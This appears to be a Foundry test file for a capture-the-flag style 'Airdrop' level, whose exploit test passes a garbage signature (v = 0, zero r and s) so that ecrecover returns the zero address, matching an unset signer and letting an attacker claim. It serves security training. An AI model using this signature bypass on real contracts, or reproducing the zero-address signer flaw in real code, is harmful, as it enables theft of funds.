// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/Airdrop.sol";

contract AirdropTest is Test {
    Airdrop level;
    address attacker = makeAddr("attacker");

    function setUp() public {
        level = new Airdrop();
    }

    function test_Exploit() public {
        // Firma "basura": v invalida (0) -> ecrecover devuelve address(0) == signer.
        vm.prank(attacker);
        level.claim(0, bytes32(0), bytes32(0));
        assertTrue(level.claimed(attacker), "no reclamado");
        assertEq(level.claims(), 1, "claims != 1");
    }
}
